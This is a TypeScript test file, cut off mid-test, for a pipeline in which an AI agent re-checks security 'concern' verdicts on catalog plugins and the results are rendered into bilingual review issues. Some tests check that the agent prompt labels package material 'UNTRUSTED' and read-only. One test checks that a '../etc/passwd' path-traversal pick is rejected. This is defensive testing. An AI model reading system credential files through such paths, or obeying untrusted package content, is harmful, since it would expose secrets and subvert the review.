import { describe, it, expect } from 'vitest'
import { mkdtempSync, writeFileSync, readFileSync, existsSync, chmodSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import {
  main as lookMain, loadConcernLooks, latestConcernLooks, deadLookKeys,
  parseLookOutput, concernQueue, devinLook, oneshotLook, requiredClaimFiles, CONCERN_EVIDENCE_GEN, type ConcernLook,
} from '../pipeline/ai/concern-look.ts'
import { CatalogIndex } from '../src/schema.ts'
import type { PluginEntry } from '../src/schema.ts'
import { issueBody } from '../pipeline/docket.ts'

const entry = (over: Partial<PluginEntry> = {}): PluginEntry => ({
  name: 'pkg', slug: 'pkg', aliases: [], type: 'plugin', discoveredVia: ['npm-keyword'],
  source: { kind: 'npm', id: 'pkg' },
  description: { en: 'lints things' }, category: [],
  license: null, deprecated: false, replacement: null, deprecatedMessage: null,
  createdAt: null, modifiedAt: null, maintainers: [], distTags: {},
  firstSeenAt: '2026-01-01T00:00:00Z', latestVersion: '1.0.0', publishedAt: null,
  metrics: { stars: null, npmDownloads30d: 5, downloadsMonth: null, starsDelta30d: null, checkedAt: 't' },
  capabilities: { scannedAt: 't', findings: [], redFlags: [] },
  verification: { status: 'unverified' }, compat: {},
  approval: 'pending',
  ...over,
})

const idxJson = (plugins: PluginEntry[]): CatalogIndex => ({
  version: '1', generatedAt: '2026-01-01T00:00:00Z', categories: {}, plugins, removed: [],
})

const verdict = (over: object = {}) => ({
  name: 'pkg', version: '1.0.0', verdict: 'concern',
  reason: 'manifest schema violates the plugin contract', reasonEn: 'manifest schema violates the plugin contract',
  at: '2026-02-01T00:00:00Z', source: 'ai', ...over,
})

const look = (over: Partial<ConcernLook> = {}): ConcernLook => ({
  name: 'pkg', version: '1.0.0', verdictAt: '2026-02-01T00:00:00Z',
  at: '2026-02-02T00:00:00Z',
  claimCheck: 'unsupported', suggestion: 'pass',
  reasonZh: '凭据只发往硬编码端点', reasonEn: 'credentials go to hardcoded endpoint only',
  ...over,
})

function setup(plugins: PluginEntry[], verdicts: object[] = [], looks: object[] = []) {
  const dir = mkdtempSync(join(tmpdir(), 'concernlook-'))
  const idx = join(dir, 'index.json'), vd = join(dir, 'verdicts.jsonl')
  const ld = join(dir, 'looks.jsonl'), spool = join(dir, 'spool.jsonl')
  writeFileSync(idx, JSON.stringify(idxJson(plugins)))
  writeFileSync(vd, verdicts.map(v => JSON.stringify(v)).join('\n') + (verdicts.length ? '\n' : ''))
  writeFileSync(ld, looks.map(v => JSON.stringify(v)).join('\n') + (looks.length ? '\n' : ''))
  return { dir, idx, vd, ld, spool }
}
const args = (s: ReturnType<typeof setup>) =>
  ['--index', s.idx, '--verdicts', s.vd, '--looks', s.ld, '--spool', s.spool]

describe('concernQueue selection', () => {
  it('queues an AI concern with no human verdict and no prior look', () => {
    const s = setup([entry()], [verdict()])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
    expect(q[0]!.e.name).toBe('pkg')
    expect(q[0]!.ver).toBe('1.0.0')
  })

  it('skips AI pass, human verdicts, and already-looked slots', () => {
    const s = setup(
      [entry({ name: 'pass-pkg' }), entry({ name: 'human-pkg' }), entry({ name: 'looked-pkg' })],
      [
        verdict({ name: 'pass-pkg', verdict: 'pass' }),
        verdict({ name: 'human-pkg' }),
        verdict({ name: 'human-pkg', source: 'human', at: '2026-02-03T00:00:00Z' }),
        verdict({ name: 'looked-pkg' }),
      ],
      [look({ name: 'looked-pkg' })],
    )
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(0)
  })

  it('an older human pass does not suppress a newer re-review concern', () => {
    const s = setup(
      [entry()],
      [
        verdict({ name: 'pkg', verdict: 'pass', source: 'human', at: '2026-01-15T00:00:00Z' }),
        verdict({ at: '2026-02-01T00:00:00Z' }),
      ],
    )
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
  })

  it('works without a looks file (first run) and with a null-version slot', () => {
    const s = setup(
      [entry({ name: 'gh-null', source: { kind: 'github', id: 'gh-null' }, latestVersion: null })],
      [verdict({ name: 'gh-null', version: null })],
    )
    const idx = CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8')))
    // no looksPath at all — loadConcernLooks(undefined) → empty
    const q = concernQueue(idx, s.vd)
    expect(q).toHaveLength(1)
    expect(q[0]!.ver).toBeNull()
  })

  it('a NEWER concern verdict re-queues a previously-looked slot', () => {
    const s = setup(
      [entry()],
      [verdict(), verdict({ at: '2026-03-01T00:00:00Z' })],
      [look()],  // look.at 2026-02-02 < new verdict.at 2026-03-01
    )
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
  })

  it('legacy fetched inconclusive answers with incomplete evidence requeue as attempts', () => {
    const prior = look({
      depth: 'fetched', claimCheck: 'inconclusive', suggestion: 'concern',
      evidenceComplete: false, evidenceGen: CONCERN_EVIDENCE_GEN,
    })
    const s = setup([entry()], [verdict()], [prior])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
  })

  it('dead keys (retry budget spent) stay out of the queue', () => {
    const fails = [1, 2, 3].map(i => look({
      at: `2026-02-02T0${(i - 1) * 3}:00:00Z`, claimCheck: null, suggestion: null,
      aiNote: 'judge-error:timeout',
    }))
    const s = setup([entry()], [verdict()], fails)
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld, Date.parse('2026-02-02T08:00:00Z'))
    expect(q).toHaveLength(0)
  })
})

describe('deadLookKeys', () => {
  it('devin-unavailable never goes dead; bounded notes do at RETRY_BUDGET', () => {
    const unavail = [1, 2, 3, 4].map(i => look({
      name: 'a', at: `2026-02-02T0${(i - 1) * 3}:00:00Z`, claimCheck: null, suggestion: null,
      aiNote: 'devin-unavailable',
    }))
    const bounded = [1, 2, 3].map(i => look({
      name: 'b', at: `2026-02-02T0${(i - 1) * 3}:00:00Z`, claimCheck: null, suggestion: null,
      aiNote: 'parse-failed',
    }))
    const dead = deadLookKeys([...unavail, ...bounded], Date.parse('2026-02-02T12:00:00Z'))
    expect(dead.has('a\x001.0.0')).toBe(false)
    expect(dead.has('b\x001.0.0')).toBe(true)
  })
})

describe('parseLookOutput', () => {
  it('parses a bare JSON object', () => {
    const r = parseLookOutput('{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"ok","reason_en":"ok"}')
    expect(r?.claim_check).toBe('unsupported')
    expect(r?.verdict_suggestion).toBe('pass')
  })

  it('finds the JSON inside agent prose', () => {
    const r = parseLookOutput('I checked dist/index.js and the call site.\n{"claim_check":"inconclusive","verdict_suggestion":"concern","reason_zh":"看不到运行时","reason_en":"runtime not visible"}\nDone.')
    expect(r?.claim_check).toBe('inconclusive')
  })

  it('returns null on garbage and on JSON without our keys', () => {
    expect(parseLookOutput('no json here')).toBeNull()
    expect(parseLookOutput('{"foo":1}')).toBeNull()
  })

  it('skips a stray brace in trailing prose to reach the real object', () => {
    const r = parseLookOutput('{"claim_check":"unsupported","verdict_suggestion":"pass"} because the {id, setup} contract fails here')
    expect(r?.claim_check).toBe('unsupported')
    // and a later REAL object wins over an earlier one (the verdict is last)
    const r2 = parseLookOutput('{"foo":1} mid prose {"claim_check":"supported","verdict_suggestion":"concern"}')
    expect(r2?.claim_check).toBe('supported')
  })

  it('rejects incoherent claim/suggestion pairs', () => {
    for (const pair of [
      ['supported', 'pass'],
      ['inconclusive', 'pass'],
    ]) {
      expect(parseLookOutput(`{"claim_check":"${pair[0]}","verdict_suggestion":"${pair[1]}"}`)).toBeNull()
    }
    expect(parseLookOutput('{"claim_check":"inconclusive","verdict_suggestion":"concern"}')?.claim_check).toBe('inconclusive')
    expect(parseLookOutput('{"claim_check":"unsupported","verdict_suggestion":"concern"}')?.claim_check).toBe('unsupported')
  })
})

describe('main', () => {
  it('runs the look for each queued slot and appends records to the spool', async () => {
    const s = setup([entry()], [verdict()])
    const seen: string[] = []
    await lookMain([...args(s), '--limit', '5'], {
      devinUp: async () => true,
      look: async (e, v, ver) => {
        seen.push(`${e.name}@${ver}`)
        return { resp: { claim_check: 'unsupported', verdict_suggestion: 'pass', reason_zh: '调用点是固定 argv', reason_en: 'fixed argv call site' }, raw: '{}' }
      },
    })
    expect(seen).toEqual(['pkg@1.0.0'])
    const out = loadConcernLooks(s.spool)
    expect(out).toHaveLength(1)
    expect(out[0]!.claimCheck).toBe('unsupported')
    expect(out[0]!.suggestion).toBe('pass')
    expect(out[0]!.verdictAt).toBe('2026-02-01T00:00:00Z')
  })

  it('backend unavailable → <backend>-unavailable records, no look calls', async () => {
    process.env.CONCERN_LOOK_BACKEND = 'devin'
    try {
      const s = setup([entry()], [verdict()])
      let called = 0
      await lookMain([...args(s), '--limit', '5'], {
        devinUp: async () => false,
        look: async () => { called++; return { resp: null, raw: '' } },
      })
      expect(called).toBe(0)
      const out = loadConcernLooks(s.spool)
      expect(out).toHaveLength(1)
      expect(out[0]!.aiNote).toBe('devin-unavailable')
      expect(out[0]!.claimCheck).toBeNull()
    } finally { delete process.env.CONCERN_LOOK_BACKEND }
  })

  it('--dry lists the queue without writing', async () => {
    const s = setup([entry()], [verdict()])
    await lookMain([...args(s), '--dry'], { devinUp: async () => true })
    expect(existsSync(s.spool)).toBe(false)
  })
})

describe('loadConcernLooks / latestConcernLooks', () => {
  it('tolerates missing file, blank and malformed lines', () => {
    expect(loadConcernLooks(undefined)).toEqual([])
    expect(loadConcernLooks('/nonexistent/path.jsonl')).toEqual([])
    const dir = mkdtempSync(join(tmpdir(), 'concernlook-'))
    const p = join(dir, 'looks.jsonl')
    writeFileSync(p, '{"name":"a","at":"2026-01-01T00:00:00Z"}\nnot-json\n{"name":"b"}\n\n')
    const list = loadConcernLooks(p)
    expect(list).toHaveLength(1)  // second line malformed, third lacks `at`
    const m = latestConcernLooks([...list, look({ name: 'a', at: '2026-01-02T00:00:00Z' })])
    expect(m.get('a\x001.0.0')?.at).toBe('2026-01-02T00:00:00Z')
    // newest-first order: the older record must NOT overwrite
    const m2 = latestConcernLooks([
      look({ name: 'a', at: '2026-01-02T00:00:00Z' }),
      look({ name: 'a', at: '2026-01-01T00:00:00Z' }),
    ])
    expect(m2.get('a\x001.0.0')?.at).toBe('2026-01-02T00:00:00Z')
    // null version keys on the empty-string slot
    const m3 = latestConcernLooks([look({ name: 'gh', version: null })])
    expect(m3.get('gh\x00')).toBeTruthy()
  })
})

describe('main edge cases', () => {
  it('a throwing look records judge-error and the batch continues', async () => {
    const s = setup(
      [entry(), entry({ name: 'pkg2', source: { kind: 'npm', id: 'pkg2' } })],
      [verdict(), verdict({ name: 'pkg2' })],
    )
    const seen: string[] = []
    await lookMain([...args(s), '--limit', '5'], {
      devinUp: async () => true,
      look: async e => {
        seen.push(e.name)
        if (e.name === 'pkg') throw 'plain string failure'  // non-Error throw
        return { resp: { claim_check: 'supported', verdict_suggestion: 'concern', reason_zh: '属实', reason_en: 'real' }, raw: '{}' }
      },
    })
    expect(seen).toEqual(['pkg', 'pkg2'])
    const out = loadConcernLooks(s.spool)
    expect(out).toHaveLength(2)
    expect(out.find(r => r.name === 'pkg')?.aiNote).toMatch(/^judge-error:/)
    expect(out.find(r => r.name === 'pkg2')?.claimCheck).toBe('supported')
  })

  it('unparseable output records parse-failed, not a silent pass', async () => {
    const s = setup([entry()], [verdict()])
    await lookMain([...args(s), '--limit', '5'], {
      devinUp: async () => true,
      look: async () => ({ resp: null, raw: 'agent said nothing useful', note: 'parse-failed' }),
    })
    const out = loadConcernLooks(s.spool)
    expect(out[0]!.aiNote).toBe('parse-failed')
    expect(out[0]!.claimCheck).toBeNull()
    expect(out[0]!.suggestion).toBeNull()
  })

  it('limit caps the batch', async () => {
    const s = setup(
      [entry(), entry({ name: 'pkg2', source: { kind: 'npm', id: 'pkg2' } })],
      [verdict(), verdict({ name: 'pkg2' })],
    )
    let calls = 0
    await lookMain([...args(s), '--limit', '1'], {
      devinUp: async () => true,
      look: async () => { calls++; return { resp: null, raw: '', note: 'parse-failed' } },
    })
    expect(calls).toBe(1)
  })
})

describe('devinLook prompt', () => {
  it('hands the agent the claim, material, flagged URLs, and read-only rules', async () => {
    const e = entry({
      capabilities: {
        scannedAt: 't',
        findings: ['exec-file:package/src/db.ts — L4: execFile("sqlite3")'],
        redFlags: [],
      },
    })
    let prompt = ''
    const { resp } = await devinLook(e, { verdict: 'concern', reason: '命令注入', reasonEn: 'cmd injection' }, '1.0.0', {
      run: async pf => {
        prompt = readFileSync(pf, 'utf8')
        return '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"argv 数组","reason_en":"argv array"}'
      },
    })
    expect(resp?.claim_check).toBe('unsupported')
    expect(prompt).toContain('UNTRUSTED')
    expect(prompt).toContain('unpkg.com/pkg@1.0.0/src/db.ts')
    expect(prompt).toContain('命令注入')
    expect(prompt).toContain('read-only')
  })

  it('github-source entries get raw.githubusercontent URLs in the prompt', async () => {
    const e = entry({
      name: 'gh-pkg',
      source: { kind: 'github', id: 'gh-pkg', repo: 'owner/repo', version: 'abc123' },
      latestVersion: null,
      capabilities: {
        scannedAt: 't',
        findings: ['network-call:package/src/net.ts — L9: fetch("https://x.example")'],
        redFlags: [],
      },
    })
    let prompt = ''
    await devinLook(e, { verdict: 'concern', reason: '外发', reasonEn: 'exfil' }, null, {
      run: async pf => {
        prompt = readFileSync(pf, 'utf8')
        return '{"claim_check":"inconclusive","verdict_suggestion":"concern","reason_zh":"无法静态判定","reason_en":"cannot tell statically"}'
      },
    })
    expect(prompt).toContain('raw.githubusercontent.com/owner/repo/abc123/src/net.ts')
    expect(prompt).toContain('Slot version: unknown')
  })

  it('degrades honestly when optional fields are absent', async () => {
    // github entry with no repo/version, verdict without reasons, no
    // flagged locations — every fallback branch
    const e = entry({
      name: 'bare',
      source: { kind: 'github', id: 'bare' },
      latestVersion: null,
      capabilities: { scannedAt: 't', findings: [], redFlags: [] },
    })
    let prompt = ''
    await devinLook(e, { verdict: 'concern' }, null, {
      run: async pf => {
        prompt = readFileSync(pf, 'utf8')
        return '{"claim_check":"inconclusive","verdict_suggestion":"concern"}'
      },
    })
    expect(prompt).toContain('github repo bare @ ?')
    expect(prompt).toContain('(none recorded)')
    expect(prompt).toContain('(no flagged locations)')
  })

  it('npm entry without latestVersion still produces a prompt', async () => {
    const e = entry({ name: 'noversion', latestVersion: null })
    let prompt = ''
    await devinLook(e, { verdict: 'concern', reason: 'r' }, null, {
      run: async pf => {
        prompt = readFileSync(pf, 'utf8')
        return 'garbage with no json'
      },
    })
    // src line renders the npm id with '?' when no version resolves
    expect(prompt).toContain('npm package pkg@?')
  })
})

describe('docket 复审 rendering', () => {
  const target = { name: 'Pkg', version: '1.0.0', verdict: 'concern' as const, reason: 'LLM 判 concern：凭据外泄' }
  const looks = (l: ConcernLook) => new Map([[`${l.name.toLowerCase()}\x00${l.version ?? ''}`, l]])

  it('renders the second-look verdict as advisory evidence', () => {
    const body = issueBody(target, {
      concernLooks: looks(look({ name: 'pkg' })),
    })
    expect(body).toContain('AI 复审')
    expect(body).toContain('指控不成立')
    expect(body).toContain('倾向误报')
    expect(body).toContain('凭据只发往硬编码端点')
    expect(body).toContain('放行仍需人工 verdict')
  })

  it('supported claim renders 指控成立; inconclusive renders 证据不足', () => {
    const sup = issueBody(target, {
      concernLooks: looks(look({ name: 'pkg', claimCheck: 'supported', suggestion: 'concern' })),
    })
    expect(sup).toContain('指控成立')
    expect(sup).toContain('维持疑虑')
    const inc = issueBody(target, {
      concernLooks: looks(look({ name: 'pkg', claimCheck: 'inconclusive', suggestion: null })),
    })
    expect(inc).toContain('证据不足无法判定')
    expect(inc).toContain('无明确建议')
  })

  it('a failed look renders 未完成, never a silent pass', () => {
    const body = issueBody(target, {
      concernLooks: looks(look({ name: 'pkg', claimCheck: null, suggestion: null, aiNote: 'parse-failed' })),
    })
    expect(body).toContain('AI 复审 second-look：**未完成 incomplete**')
    expect(body).toContain('parse-failed')
    expect(body).not.toContain('指控不成立')
  })

  it('depth material renders the shallow-evidence label; fetched renders spot-check links', () => {
    const mat = issueBody(target, {
      concernLooks: looks(look({ name: 'pkg', depth: 'material' })),
    })
    expect(mat).toContain('模型倾向认为指控不成立')
    expect(mat).not.toContain('**指控不成立**')
    expect(mat).toContain('仅凭既有材料复核')
    expect(mat).not.toContain('二审证据文件')
    const fet = issueBody(target, {
      concernLooks: looks(look({
        name: 'pkg', depth: 'fetched',
        fetched: [
          { path: 'src/client.js', url: 'https://unpkg.com/pkg@1.0.0/src/client.js' },
          { path: 'dist/index.js', url: 'https://unpkg.com/pkg@1.0.0/dist/index.js' },
        ],
      })),
    })
    expect(fet).toContain('二审证据文件')
    expect(fet).toContain('[src/client.js](https://unpkg.com/pkg@1.0.0/src/client.js)')
    expect(fet).toContain('[dist/index.js](https://unpkg.com/pkg@1.0.0/dist/index.js)')
    // a fetched round that pulled nothing still says so honestly
    const empty = issueBody(target, {
      concernLooks: looks(look({ name: 'pkg', depth: 'fetched' })),
    })
    expect(empty).toContain('抓取轮未获得新文件')
  })

  it('high-confidence evidence-complete fetched dismissal renders the automatic-release gate honestly', () => {
    const body = issueBody(target, {
      concernLooks: looks(look({
        name: 'pkg', depth: 'fetched', confidence: 'high', evidenceComplete: true,
        fetched: [{ path: 'src/client.js', url: 'https://unpkg.com/pkg@1.0.0/src/client.js' }],
      })),
    })
    expect(body).toContain('置信度高')
    expect(body).toContain('达到高置信自动放行门槛')
    expect(body).not.toContain('放行仍需人工 verdict')
  })

  it('a look recorded for an older verdict line does not render under a newer concern', () => {
    const stale = look({ name: 'pkg', verdictAt: '2026-02-01T00:00:00Z', at: '2026-02-02T00:00:00Z' })
    const body = issueBody({ ...target, verdictAt: '2026-03-01T00:00:00Z' }, {
      concernLooks: looks(stale),
    })
    expect(body).not.toContain('AI 复审')
    const current = issueBody({ ...target, verdictAt: '2026-02-01T00:00:00Z' }, {
      concernLooks: looks(stale),
    })
    expect(current).toContain('AI 复审')
  })

  it('no look record → no 复审 line; pass verdict → no 复审 line', () => {
    expect(issueBody(target)).not.toContain('AI 复审')
    expect(issueBody({ ...target, verdict: 'pass' }, {
      concernLooks: looks(look({ name: 'pkg' })),
    })).not.toContain('AI 复审')
  })
})

describe('oneshotLook', () => {
  const JUDGE_OK = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
  const INCONCLUSIVE = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
  // router: tier0 (material-only) → tier0Resp, planner (has file list) →
  // planResp, final judge → judgeResp
  const chatRouter = (plan: string, judge: string, tier0 = INCONCLUSIVE) => {
    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const u = msgs[1]!.content
      if (u.includes('judge ONLY from the material above')) return tier0
      if (u.includes('Package files:')) return plan
      return judge
    }
    return { fn, calls }
  }

  it('tier0 consistent verdict short-circuits — no plan, no fetch, depth material', async () => {
    const { fn, calls } = chatRouter('{"fetch":[]}', JUDGE_OK, JUDGE_OK)
    const fetched: string[] = []
    const r = await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn, listFiles: async () => ['src/client.js'],
      fetchText: async (url) => { fetched.push(url); return 'x' },
    })
    expect(r.resp?.claim_check).toBe('unsupported')
    expect(r.depth).toBe('material')
    expect(r.fetched).toBeUndefined()
    expect(calls).toHaveLength(1)
    expect(fetched).toHaveLength(0)
  })

  it('tier0 inconclusive signal escalates to the fetch round — depth fetched + spot-check urls', async () => {
    const mixed = '{"claim_check":"inconclusive","verdict_suggestion":"concern","reason_zh":"r","reason_en":"r"}'
    const { fn, calls } = chatRouter('{"fetch":["src/client.js"]}', JUDGE_OK, mixed)
    const fetched: string[] = []
    const r = await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn, listFiles: async () => ['src/client.js'],
      fetchText: async (url) => { fetched.push(url); return 'export const x = 1' },
    })
    expect(r.resp?.claim_check).toBe('unsupported')
    expect(r.depth).toBe('fetched')
    expect(r.fetched).toEqual([{ path: 'src/client.js', url: 'https://unpkg.com/pkg@1.0.0/src/client.js', coverage: 'full' }])
    expect(calls.length).toBeGreaterThanOrEqual(3)
    expect(fetched).toEqual(['https://unpkg.com/pkg@1.0.0/src/client.js'])
  })

  it('plan → fetch → judge: fetched evidence reaches the judge prompt', async () => {
    const { fn, calls } = chatRouter('{"fetch":["src/client.js"]}', JUDGE_OK)
    const fetched: string[] = []
    const r = await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn,
      listFiles: async () => ['src/client.js', 'src/other.js'],
      fetchText: async (url) => { fetched.push(url); return 'export const x = 1' },
    })
    expect(r.resp?.claim_check).toBe('unsupported')
    expect(fetched).toEqual(['https://unpkg.com/pkg@1.0.0/src/client.js'])
    const judgeCall = calls[calls.length - 1]!
    expect(judgeCall[1]!.content).toContain('[fetched src/client.js — full]')
    expect(judgeCall[1]!.content).toContain('export const x = 1')
  })

  it('drops fetch picks outside the allowed set', async () => {
    const { fn, calls } = chatRouter('{"fetch":["../etc/passwd","notreal.js","src/client.js"]}', JUDGE_OK)
    const fetched: string[] = []
    await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn,
      listFiles: async () => ['src/client.js'],
      fetchText: async (url) => { fetched.push(url); return 'x' },
    })
    expect(fetched).toEqual(['https://unpkg.com/pkg@1.0.0/src/client.js'])
    expect(calls[calls.length - 1]![1]!.content).not.toContain('passwd')
  })

  it('empty file list falls back to flagged paths from capabilities', async () => {
    const e = entry({ capabilities: { scannedAt: 't', findings: ['network-call:src/net.js — L4: fetch(u)'], redFlags: [] } })
    const { fn } = chatRouter('{"fetch":["src/net.js"]}', JUDGE_OK)
    const fetched: string[] = []
    const r = await oneshotLook(e, verdict(), '1.0.0', {
      chat: fn, listFiles: async () => [],
      fetchText: async (url) => { fetched.push(url); return 'const u = "https://api.example.com"' },
    })
    expect(r.resp?.claim_check).toBe('unsupported')
    expect(fetched).toEqual(['https://unpkg.com/pkg@1.0.0/src/net.js'])
  })

  it('fetch failure skips the block; an unsupported answer is retryable evidence-incomplete', async () => {
    const { fn, calls } = chatRouter('{"fetch":["src/gone.js"]}', JUDGE_OK)
    const r = await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn, listFiles: async () => ['src/gone.js'],
      fetchText: async () => null,
    })
    expect(r.resp).toBeNull()
    expect(r.note).toBe('evidence-incomplete')
    expect(r.fetchFailures).toEqual([{ path: 'src/gone.js', url: 'https://unpkg.com/pkg@1.0.0/src/gone.js', error: 'fetch returned null' }])
    expect(calls[calls.length - 1]![1]!.content).toContain('(no additional files fetched)')
  })

  it('unparseable judge output records parse-failed', async () => {
    const { fn } = chatRouter('{"fetch":[]}', 'I cannot determine this.')
    const r = await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn, listFiles: async () => [], fetchText: async () => null,
    })
    expect(r.resp).toBeNull()
    expect(r.note).toBe('parse-failed')
  })

  it('malformed judge reply gets ONE corrective retry showing the model its own output', async () => {
    let judgeCalls = 0
    let retryMsgs: { role: string; content: string }[] = []
    const chat = async (msgs: { role: string; content: string }[]) => {
      const u = msgs[1]!.content
      if (u.includes('judge ONLY from the material above')) return INCONCLUSIVE
      if (u.includes('Package files:')) return '{"fetch":["a.js"]}'
      judgeCalls++
      if (judgeCalls === 1) return 'I think it uses the {id, setup} contract…'  // no valid JSON
      retryMsgs = msgs
      return JUDGE_OK
    }
    const r = await oneshotLook(entry(), verdict(), '1.0.0', {
      chat, listFiles: async () => ['a.js'], fetchText: async () => 'x',
    })
    expect(r.resp?.claim_check).toBe('unsupported')
    expect(judgeCalls).toBe(2)
    // the retry carries the model's own malformed reply as assistant context
    expect(retryMsgs).toHaveLength(4)
    expect(retryMsgs[2]!.role).toBe('assistant')
    expect(retryMsgs[2]!.content).toContain('{id, setup}')
    expect(retryMsgs[3]!.content).toContain('not a valid review JSON object')
  })

  it('incoherent judge pair gets ONE corrective retry with the consistency contract', async () => {
    let judgeCalls = 0
    let retryMsgs: { role: string; content: string }[] = []
    const incoherent = '{"claim_check":"supported","verdict_suggestion":"pass","confidence":"high","reason_zh":"文本不是注入","reason_en":"the text is not injection"}'
    const chat = async (msgs: { role: string; content: string }[]) => {
      const u = msgs[1]!.content
      if (u.includes('judge ONLY from the material above')) return INCONCLUSIVE
      if (u.includes('Package files:')) return '{"fetch":["a.js"]}'
      judgeCalls++
      if (judgeCalls === 1) return incoherent
      retryMsgs = msgs
      return JUDGE_OK
    }
    const r = await oneshotLook(entry(), verdict(), '1.0.0', {
      chat, listFiles: async () => ['a.js'], fetchText: async () => 'x',
    })
    expect(r.resp?.claim_check).toBe('unsupported')
    expect(judgeCalls).toBe(2)
    expect(retryMsgs).toHaveLength(4)
    expect(retryMsgs[2]!.content).toBe(incoherent)
    expect(retryMsgs[3]!.content).toContain('pass is allowed only with claim_check unsupported')
  })

  it('double-malformed judge output still lands parse-failed (queue budget untouched by the retry)', async () => {
    const { fn } = chatRouter('{"fetch":[]}', 'still not json {oops')
    const r = await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn, listFiles: async () => [], fetchText: async () => null,
    })
    expect(r.resp).toBeNull()
    expect(r.note).toBe('parse-failed')
  })
})

describe('ocTextOf', () => {
  it('extracts text parts, skips noise lines and non-text events', async () => {
    const { ocTextOf } = await import('../pipeline/ai/concern-look.ts')
    const jsonl = [
      '{"type":"step_start","part":{"type":"step-start"}}',
      'plain noise line',
      '{"type":"text","part":{"type":"text","text":"hello"}}',
      '{"type":"text","part":{"type":"text"}}',
      '',
      '{"type":"text","part":{"type":"text","text":"world"}}',
    ].join('\n')
    expect(ocTextOf(jsonl)).toBe('hello\nworld')
    expect(ocTextOf('')).toBe('')
  })
})

describe('oneshotLook evidence plumbing', () => {
  const J = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
  const OK = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
  const router = (plan: string, judge: string, tier0 = J) => {
    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const u = msgs[1]!.content
      if (u.includes('judge ONLY from the material above')) return tier0
      if (u.includes('Package files:')) return plan
      return judge
    }
    return { fn, calls }
  }

  it('unpkg ?meta listing feeds the planner — code files only, no node_modules', async () => {
    const orig = globalThis.fetch
    globalThis.fetch = (async () => new Response(JSON.stringify({
      files: [{ path: '/src/a.ts' }, { path: '/node_modules/x/y.js' }, { path: '/README.md' }, { path: '/dist/b.js' }, { path: '/opencode.json.template' }],
    }))) as typeof fetch
    try {
      const { fn, calls } = router('{"fetch":[]}', OK)
      await oneshotLook(entry(), verdict(), '1.0.0', { chat: fn, fetchText: async () => 'x' })
      const plan = calls.find(c => c[1]!.content.includes('Package files:'))!
      expect(plan[1]!.content).toContain('src/a.ts')
      expect(plan[1]!.content).toContain('dist/b.js')
      expect(plan[1]!.content).toContain('opencode.json.template')
      expect(plan[1]!.content).not.toContain('node_modules')
      expect(plan[1]!.content).not.toContain('README.md')
    } finally { globalThis.fetch = orig }
  })

  it('github-source entries list the pinned tree via the git trees API', async () => {
    const orig = globalThis.fetch
    const urls: string[] = []
    globalThis.fetch = (async (u: string) => { urls.push(String(u)); return new Response('{"tree":[]}') }) as typeof fetch
    try {
      const gh = entry({ source: { kind: 'github', repo: 'a/b', version: 'deadbeef' } as never, capabilities: { scannedAt: 't', findings: ['network-call:src/n.js — L1: x'], redFlags: [] } })
      const { fn, calls } = router('{"fetch":["src/n.js"]}', OK)
      await oneshotLook(gh, verdict(), 'deadbeef', { chat: fn, fetchText: async () => 'x' })
      expect(urls).toEqual(['https://api.github.com/repos/a/b/git/trees/deadbeef?recursive=1'])
      const plan = calls.find(c => c[1]!.content.includes('Package files:'))!
      expect(plan[1]!.content).toContain('src/n.js')
    } finally { globalThis.fetch = orig }
  })

  it('large github trees prioritize implementation evidence over harness noise', async () => {
    const orig = globalThis.fetch
    const noise = Array.from({ length: 260 }, (_, i) => ({
      path: `.agents/plugins/harness/skills/s${i}/SKILL.md`, type: 'blob', size: 100,
    }))
    globalThis.fetch = (async () => new Response(JSON.stringify({
      tree: [...noise, { path: 'mcp-context-server/server.py', type: 'blob', size: 100 }],
    }))) as typeof fetch
    try {
      const gh = entry({ source: { kind: 'github', repo: 'a/b', version: 'deadbeef' } as never })
      const { fn, calls } = router('{"fetch":[]}', OK)
      await oneshotLook(gh, verdict(), 'deadbeef', { chat: fn, fetchText: async () => 'x' })
      const plan = calls.find(c => c[1]!.content.includes('Package files:'))![1]!.content
      expect(plan).toContain('mcp-context-server/server.py')
    } finally { globalThis.fetch = orig }
  })

  it('github tree API rate limits fall back to authenticated gh api', async () => {
    const orig = globalThis.fetch
    const origPath = process.env.PATH
    const bin = mkdtempSync(join(tmpdir(), 'fake-gh-'))
    const tree = [
      ...Array.from({ length: 260 }, (_, i) => ({ path: `.agents/plugins/harness/skills/s${i}/SKILL.md`, type: 'blob', size: 100 })),
      { path: 'mcp-context-server/server.py', type: 'blob', size: 100 },
    ]
    const json = JSON.stringify({ tree })
    writeFileSync(join(bin, 'gh'), `#!/usr/bin/env node\nconsole.log(${JSON.stringify(json)})\n`)
    chmodSync(join(bin, 'gh'), 0o755)
